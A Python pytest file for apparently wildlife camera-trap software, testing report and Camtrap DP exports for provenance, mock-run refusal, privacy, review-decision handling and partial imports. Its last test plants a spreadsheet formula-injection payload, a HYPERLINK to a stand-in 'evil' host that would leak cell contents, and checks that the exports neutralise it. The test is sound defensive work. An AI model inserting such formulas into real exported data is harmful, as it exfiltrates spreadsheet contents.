"""Gate G7 (M9): range report export - wording, provenance, mock refusal, privacy."""

from __future__ import annotations

import csv
import json

import pytest
from test_grouping import add_capture, add_detection, ts

from vanam.config import load_config
from vanam.events.fusion import fuse_events
from vanam.events.grouping import group_events
from vanam.export.report import FOOTER, MULTI, ExportError, export_report
from vanam.review import record_review
from vanam.timeutil import now_utc
from vanam.users import add_user


def _nonmock_run(project, is_mock=0):
    with project.conn:
        det = json.dumps({"role": "detector", "name": "MegaDetector",
                          "version": "MDV6-apa-rtdetr-e", "label_set_id": None,
                          "weights_sha256": ["abc"], "license": "Apache-2.0",
                          "use_restriction": None,
                          "source_url": "https://zenodo.org/records/15398270"})
        cur = project.conn.execute(
            "INSERT INTO model_run(started_at, finished_at, adapter, detector_json, "
            "params_json, is_mock) VALUES (?, ?, 'stock', ?, '{}', ?)",
            (now_utc(), now_utc(), det, is_mock))
        return cur.lastrowid


@pytest.fixture
def exportenv(project):
    toml = project.root / "vanam.toml"
    toml.write_text(toml.read_text(encoding="utf-8").replace(
        "# event_gap_seconds = 300", "event_gap_seconds = 300").replace(
        "placeholder_thresholds_accepted = false",
        "placeholder_thresholds_accepted = true"), encoding="utf-8")
    project.config = load_config(project.root)
    with project.conn:
        project.conn.execute(
            "INSERT INTO import_batch(started_at, finished_at, source_label, status) "
            "VALUES (?, ?, 'test', 'complete')", (now_utc(), now_utc()))
        project.conn.execute("INSERT INTO camera(code, name) VALUES ('C1', 'Cam One')")
    add_user(project, "rani", "ranger", "rani-password-1")
    return project


def test_report_counts_labels_gap_wording_and_provenance(exportenv, tmp_path):
    run_id = _nonmock_run(exportenv)
    cap1 = add_capture(exportenv, utc=ts(0))
    add_detection(exportenv, cap1, "animal", 0.9, labels=[("deer", 0.9)],
                  model_run_id=run_id)
    cap2 = add_capture(exportenv, utc=ts(3600))
    add_detection(exportenv, cap2, "person", 0.8, model_run_id=run_id)
    cap3 = add_capture(exportenv, utc=None)  # time unknown
    add_detection(exportenv, cap3, "animal", 0.7, labels=[("gaur", 0.7)],
                  model_run_id=run_id)
    gr = group_events(exportenv).run_id
    fuse_events(exportenv, gr)
    # one human-confirmed event
    record_review(exportenv, 1, "accept", user_id=1, labels=["sambar deer"])

    res = export_report(exportenv, tmp_path / "exports")
    csv_text = res.csv_path.read_text(encoding="utf-8")
    html_text = res.html_path.read_text(encoding="utf-8")
    assert FOOTER in csv_text and FOOTER in html_text
    assert MULTI in csv_text and MULTI in html_text
    assert "sambar deer" in csv_text            # human-confirmed label
    assert "person" in csv_text                  # person/vehicle events counted
    assert "time-unknown" in csv_text
    assert "MegaDetector" in csv_text and "MDV6-apa-rtdetr-e" in csv_text
    assert "gap_seconds=300" in csv_text
    # no image content or paths in the report
    assert ".jpg" not in csv_text and "originals/" not in csv_text


def test_report_refuses_mock_runs(exportenv, tmp_path):
    run_id = _nonmock_run(exportenv, is_mock=1)
    exportenv.conn.execute("UPDATE model_run SET adapter='mock' WHERE id=?", (run_id,))
    cap1 = add_capture(exportenv, utc=ts(0))
    add_detection(exportenv, cap1, "animal", 0.9, labels=[("deer", 0.9)],
                  model_run_id=run_id)
    gr = group_events(exportenv).run_id
    fuse_events(exportenv, gr)
    with pytest.raises(ExportError, match="MOCK"):
        export_report(exportenv, tmp_path / "exports")


def test_report_refuses_when_nothing_analyzed(exportenv, tmp_path):
    add_capture(exportenv, utc=ts(0))
    group_events(exportenv)
    with pytest.raises(ExportError):
        export_report(exportenv, tmp_path / "exports")


def test_camtrap_dp_validates_and_respects_privacy(exportenv, tmp_path):
    from vanam.export.camtrap_dp import export_camtrap_dp

    exportenv.conn.execute("UPDATE camera SET lat=12.9, lon=80.2 WHERE code='C1'")
    run_id = _nonmock_run(exportenv)
    cap1 = add_capture(exportenv, utc=ts(0))
    add_detection(exportenv, cap1, "animal", 0.9, labels=[("deer", 0.9)],
                  model_run_id=run_id)
    cap2 = add_capture(exportenv, utc=ts(3600))
    add_detection(exportenv, cap2, "person", 0.8, model_run_id=run_id)
    exportenv.conn.execute("UPDATE capture SET restricted=1 WHERE id=?", (cap2,))
    gr = group_events(exportenv).run_id
    fuse_events(exportenv, gr)
    record_review(exportenv, 1, "accept", user_id=1, labels=["sambar deer"])

    res = export_camtrap_dp(exportenv, tmp_path / "camtrap")
    assert res.package_path.is_file()
    media = (res.out_dir / "media.csv").read_text(encoding="utf-8")
    obs = (res.out_dir / "observations.csv").read_text(encoding="utf-8")
    dep = (res.out_dir / "deployments.csv").read_text(encoding="utf-8")
    # restricted capture's media row excluded; its event observation kept as a count
    assert f"med-{cap2}" not in media
    assert f"med-{cap1}" in media
    assert "sambar deer" in obs and "human" in obs
    assert "machine" in obs
    assert "12.9" in dep
    # G7: the package validates against the vendored Camtrap DP 1.0.2 schemas
    assert res.validation_errors == [], res.validation_errors


def test_camtrap_dp_missing_fields_become_checklist_not_guesses(exportenv, tmp_path):
    from vanam.export.camtrap_dp import export_camtrap_dp

    run_id = _nonmock_run(exportenv)  # camera C1 has no coordinates
    cap1 = add_capture(exportenv, utc=None)  # no capture time
    add_detection(exportenv, cap1, "animal", 0.9, labels=[("deer", 0.9)],
                  model_run_id=run_id)
    gr = group_events(exportenv).run_id
    fuse_events(exportenv, gr)
    res = export_camtrap_dp(exportenv, tmp_path / "camtrap")
    text = "\n".join(res.checklist)
    assert "coordinates missing" in text
    assert "capture time missing" in text or "no captures with known times" in text
    assert res.validation_errors  # invalid against the spec, and we say so


def test_camtrap_dp_refuses_mock(exportenv, tmp_path):
    from vanam.export.camtrap_dp import export_camtrap_dp

    run_id = _nonmock_run(exportenv, is_mock=1)
    exportenv.conn.execute("UPDATE model_run SET adapter='mock' WHERE id=?", (run_id,))
    cap1 = add_capture(exportenv, utc=ts(0))
    add_detection(exportenv, cap1, "animal", 0.9, labels=[("deer", 0.9)],
                  model_run_id=run_id)
    gr = group_events(exportenv).run_id
    fuse_events(exportenv, gr)
    with pytest.raises(ExportError, match="MOCK"):
        export_camtrap_dp(exportenv, tmp_path / "camtrap")


def test_camtrap_undo_does_not_resurrect_human_label(exportenv, tmp_path):
    from vanam.export.camtrap_dp import export_camtrap_dp
    from vanam.review import undo_last

    run = _nonmock_run(exportenv)
    cap = add_capture(exportenv, utc=ts(0))
    add_detection(exportenv, cap, 'animal', 0.9, labels=[('deer', 0.9)], model_run_id=run)
    gr = group_events(exportenv).run_id
    fuse_events(exportenv, gr)
    record_review(exportenv, 1, 'correct', user_id=1, labels=['undone-label'])
    undo_last(exportenv, 1, user_id=1)
    out = export_camtrap_dp(exportenv, tmp_path / 'out')
    assert 'undone-label' not in (out.out_dir / 'observations.csv').read_text()


# --- the ranger's latest decision wins (D-074) ---------------------------------------------------

def _rows(csv_path):
    """{(section, label, source): count} of the counting part of the report."""
    out = {}
    with csv_path.open(encoding="utf-8", newline="") as f:
        for row in csv.reader(f):
            if not row:
                break
            if row[0] != "camera":
                out[tuple(row[1:4])] = out.get(tuple(row[1:4]), 0) + int(row[4])
    return out


def _deer_event(project, tmp_path):
    """One event with the machine suggestions deer (rank 1) and gaur (rank 2)."""
    run = _nonmock_run(project)
    cap = add_capture(project, utc=ts(0))
    add_detection(project, cap, "animal", 0.9, labels=[("deer", 0.8), ("gaur", 0.6)],
                  model_run_id=run)
    fuse_events(project, group_events(project).run_id)
    return project.conn.execute("SELECT id FROM event").fetchone()[0]


SPECIES = "detection events by label"
MACHINE_DEER = (SPECIES, "deer", "machine")
EMPTY = ("events marked empty", "-", "human")
NO_LABEL = ("events with no label", "-", "human")


def _suggestion(project, label):
    return project.conn.execute("SELECT id FROM event_suggestion WHERE label=?",
                                (label,)).fetchone()[0]


def test_report_uses_the_machine_label_only_until_someone_decides(exportenv, tmp_path):
    from vanam.review import undo_last

    eid = _deer_event(exportenv, tmp_path)

    def report():
        return _rows(export_report(exportenv, tmp_path / "r").csv_path)
    assert report() == {MACHINE_DEER: 1}
    record_review(exportenv, eid, "mark_empty", user_id=1)
    assert report() == {EMPTY: 1}
    undo_last(exportenv, eid, user_id=1)
    assert report() == {MACHINE_DEER: 1}
    record_review(exportenv, eid, "reject", user_id=1,
                  rejected_suggestion_ids=[_suggestion(exportenv, "deer")])
    assert report() == {NO_LABEL: 1}                 # not the next machine guess either
    record_review(exportenv, eid, "correct", user_id=1, labels=["sambar deer"])
    assert report() == {(SPECIES, "sambar deer", "human"): 1}


@pytest.mark.parametrize("first,expected", [
    ("mark_empty", {EMPTY: 1}), ("accept", {(SPECIES, "deer", "human"): 1})])
def test_skipping_later_does_not_bring_the_machine_label_back(
        exportenv, tmp_path, first, expected):
    eid = _deer_event(exportenv, tmp_path)
    record_review(exportenv, eid, first, user_id=1,
                  labels=["deer"] if first == "accept" else None)
    record_review(exportenv, eid, "skip", user_id=1)
    assert _rows(export_report(exportenv, tmp_path / "r").csv_path) == expected


def test_skip_alone_is_not_a_decision(exportenv, tmp_path):
    record_review(exportenv, _deer_event(exportenv, tmp_path), "skip", user_id=1)
    assert _rows(export_report(exportenv, tmp_path / "r").csv_path) == {MACHINE_DEER: 1}


def test_person_event_marked_empty_is_not_counted_but_is_pointed_out(exportenv, tmp_path):
    run = _nonmock_run(exportenv)
    cap = add_capture(exportenv, utc=ts(0))
    add_detection(exportenv, cap, "person", 0.9, model_run_id=run)
    add_detection(exportenv, cap, "animal", 0.9, labels=[("deer", 0.9)], model_run_id=run)
    fuse_events(exportenv, group_events(exportenv).run_id)
    record_review(exportenv, 1, "mark_empty", user_id=1)
    res = export_report(exportenv, tmp_path / "r")
    assert _rows(res.csv_path) == {EMPTY: 1}
    note = [c for c in res.checklist if "marked empty" in c]
    assert len(note) == 1 and note[0].startswith("1 event")
    assert note[0] in res.csv_path.read_text(encoding="utf-8")


def test_camtrap_follows_the_latest_decision(exportenv, tmp_path):
    from vanam.export.camtrap_dp import export_camtrap_dp

    exportenv.conn.execute("UPDATE camera SET lat=12.9, lon=80.2 WHERE code='C1'")
    eid = _deer_event(exportenv, tmp_path)

    def observed():
        res = export_camtrap_dp(exportenv, tmp_path / "c")
        assert res.validation_errors == []
        with (res.out_dir / "observations.csv").open(encoding="utf-8", newline="") as f:
            return [(r["observationType"], r["scientificName"], r["classificationMethod"])
                    for r in csv.DictReader(f)]
    record_review(exportenv, eid, "reject", user_id=1,
                  rejected_suggestion_ids=[_suggestion(exportenv, "deer")])
    assert observed() == [("animal", "gaur", "machine")]
    record_review(exportenv, eid, "mark_empty", user_id=1)
    assert observed() == [("blank", "", "human")]


# --- partial imports stay out until acknowledged (D-075) -----------------------------------------

@pytest.fixture
def two_batches(exportenv):
    """Batch 1 is complete (deer); batch 2 is not (gaur, an hour later)."""
    exportenv.conn.execute("UPDATE camera SET lat=12.9, lon=80.2 WHERE code='C1'")
    exportenv.conn.execute("INSERT INTO import_batch(started_at, source_label, status) "
                           "VALUES (?, 'card 2', 'partial')", (now_utc(),))
    run = _nonmock_run(exportenv)
    for i, label in enumerate(("deer", "gaur"), 1):
        cap = add_capture(exportenv, utc=ts(3600 * i))
        exportenv.conn.execute("UPDATE capture SET batch_id=? WHERE id=?", (i, cap))
        add_detection(exportenv, cap, "animal", 0.9, labels=[(label, 0.9)], model_run_id=run)
    fuse_events(exportenv, group_events(exportenv).run_id)
    return exportenv


@pytest.mark.parametrize("status", ["partial", "interrupted", "running", "failed"])
def test_unfinished_import_is_left_out_and_named(two_batches, tmp_path, status):
    two_batches.conn.execute("UPDATE import_batch SET status=? WHERE id=2", (status,))
    res = export_report(two_batches, tmp_path / "r")
    assert _rows(res.csv_path) == {MACHINE_DEER: 1}
    note = [c for c in res.checklist if "import 2" in c]
    assert len(note) == 1 and "1 event" in note[0] and "acknowledge" in note[0]
    assert note[0] in res.csv_path.read_text(encoding="utf-8")


def test_acknowledged_partial_import_is_counted_and_flagged(two_batches, tmp_path):
    from vanam.batches import acknowledge_batch

    add_user(two_batches, "oviya", "range_officer", "oviya-password-1")
    acknowledge_batch(two_batches, 2, 2, "t")
    res = export_report(two_batches, tmp_path / "r")
    assert _rows(res.csv_path) == {MACHINE_DEER: 1, (SPECIES, "gaur", "machine"): 1}
    assert any("import 2" in c and "acknowledged" in c for c in res.checklist)


def test_event_shared_with_a_partial_import_is_left_out(exportenv, tmp_path):
    exportenv.conn.execute("INSERT INTO import_batch(started_at, status) VALUES (?, 'partial')",
                           (now_utc(),))
    run = _nonmock_run(exportenv)
    for batch, second in ((1, 0), (2, 10)):
        cap = add_capture(exportenv, utc=ts(second))
        exportenv.conn.execute("UPDATE capture SET batch_id=? WHERE id=?", (batch, cap))
        add_detection(exportenv, cap, "animal", 0.9, labels=[("deer", 0.9)], model_run_id=run)
    fuse_events(exportenv, group_events(exportenv).run_id)
    assert exportenv.conn.execute("SELECT count(*) FROM event").fetchone()[0] == 1
    assert _rows(export_report(exportenv, tmp_path / "r").csv_path) == {}


def test_archive_stats_leave_out_partial_imports(two_batches, tmp_path):
    two_batches.conn.execute("UPDATE event SET review_state='archived_auto'")
    text = export_report(two_batches, tmp_path / "r").csv_path.read_text(encoding="utf-8")
    assert "detection events archived automatically,,,,1" in text
    assert "detection events archived by a person,,,,0" in text


def test_manual_archives_are_reported_apart_from_automatic_ones(two_batches, tmp_path):
    from vanam.db.repo import audit

    conn = two_batches.conn
    conn.execute("UPDATE event SET review_state='archived_auto'")
    ids = [r[0] for r in conn.execute("SELECT id FROM event ORDER BY id")]
    audit(conn, "web:x", "manual_archive", "event", ids[0], before={}, after={"user_id": 1})
    text = export_report(two_batches, tmp_path / "r").csv_path.read_text(encoding="utf-8")
    assert "detection events archived by a person,,,,1" in text
    assert "detection events archived automatically,,,,0" in text
    audit(conn, "cli", "auto_archive", "event", ids[0], after={})  # archived again, by rule
    text = export_report(two_batches, tmp_path / "r2").csv_path.read_text(encoding="utf-8")
    assert "detection events archived by a person,,,,0" in text


def test_camtrap_leaves_out_partial_imports(two_batches, tmp_path):
    from vanam.export.camtrap_dp import export_camtrap_dp

    res = export_camtrap_dp(two_batches, tmp_path / "c")
    obs = (res.out_dir / "observations.csv").read_text(encoding="utf-8")
    assert "deer" in obs and "gaur" not in obs
    media = (res.out_dir / "media.csv").read_text(encoding="utf-8")
    assert "med-1" in media and "med-2" not in media
    with (res.out_dir / "deployments.csv").open(encoding="utf-8", newline="") as f:
        row = next(csv.DictReader(f))
    assert row["deploymentStart"] == row["deploymentEnd"]    # only batch 1's capture
    assert any("import 2" in c for c in res.checklist)


def test_formula_labels_and_camera_names_are_neutralised_in_both_exports(exportenv, tmp_path):
    from vanam.export.camtrap_dp import export_camtrap_dp

    evil = '=HYPERLINK("http://evil/?"&A2,"x")'
    exportenv.conn.execute("UPDATE camera SET name=?, lat=-12.5, lon=80.2 WHERE code='C1'",
                           ("@" + "SUM(1)",))
    eid = _deer_event(exportenv, tmp_path)
    record_review(exportenv, eid, "correct", user_id=1, labels=[evil])

    rep = export_report(exportenv, tmp_path / "r").csv_path
    cam = export_camtrap_dp(exportenv, tmp_path / "c").out_dir
    for path in [rep, cam / "observations.csv", cam / "deployments.csv"]:
        with path.open(encoding="utf-8", newline="") as f:
            for row in csv.reader(f):
                for cell in row:
                    assert not cell.startswith(("=", "+", "@", "\t", "\r")), (path, cell)
    with rep.open(encoding="utf-8", newline="") as f:
        assert any(("'" + evil) in row for row in csv.reader(f))
    assert "-12.5" in (cam / "deployments.csv").read_text(encoding="utf-8")  # number intact
